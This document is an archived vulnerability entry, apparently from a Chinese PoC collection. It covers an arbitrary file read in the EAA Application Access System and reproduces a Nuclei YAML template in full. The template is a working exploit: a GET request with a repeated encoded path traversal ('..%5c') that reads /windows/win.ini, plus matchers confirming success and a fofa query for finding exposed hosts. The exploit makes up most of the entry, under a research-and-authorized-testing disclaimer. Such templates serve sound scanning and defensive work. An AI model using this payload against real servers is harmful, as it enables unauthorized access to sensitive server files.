---
title: 'eaa-app-lfi: EAA Application Access System - Arbitary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EAA Application Access System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/eaa-app-lfi.yaml
biupoc_url: https://poc.biu.life/ti/6WKKxiEGn7V_9FPtiOA78w4Ctgrl371EYXOw1X2wBWfx5Q5Anr-WpovgrVxQCjN3-hi2DVY1tE-pV1rboLoKTXcS4xYBKXZSRKtSQrLCU2mka12Cu30
references:
- https://s4e.io/tools/eaa-application-access-system-arbitrary-file-read
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
---

# eaa-app-lfi: EAA Application Access System - Arbitary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6WKKxiEGn7V_9FPtiOA78w4Ctgrl371EYXOw1X2wBWfx5Q5Anr-WpovgrVxQCjN3-hi2DVY1tE-pV1rboLoKTXcS4xYBKXZSRKtSQrLCU2mka12Cu30) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EAA Application Access System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the VA virtual application platform of Tingzhi Technology, through which an attacker can obtain sensitive information in the server.

## PoC

```yaml
id: eaa-app-lfi

info:
  name: EAA Application Access System - Arbitary File Read
  author: momika233
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the VA virtual application platform of Tingzhi Technology, through which an attacker can obtain sensitive information in the server.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%9C%86%E6%99%BA%E7%A7%91%E6%8A%80%20VA%E8%99%9A%E6%8B%9F%E5%BA%94%E7%94%A8%E5%B9%B3%E5%8F%B0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="EAA益和应用接入系统"
  tags: eaa,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c/windows/win.ini"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and

      - type: word
        part: header
        words:
          - "application/octet-stream"
          - "filename=win.ini"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022008b933dc5b95a0aabadc63cfb7b66f489d0e60a0ab3694dbcfe41445a4ac770a022002da560ad90ad13ad45a3cfbd9d496cc20f8e1c00ce852f917127c5b56cd7523:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_eaa-app-lfi-eaa-application-access-system-arbitary-file-read.yaml`](../../pocs/2025/2025_eaa-app-lfi-eaa-application-access-system-arbitary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/eaa-app-lfi.yaml
- https://s4e.io/tools/eaa-application-access-system-arbitrary-file-read
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
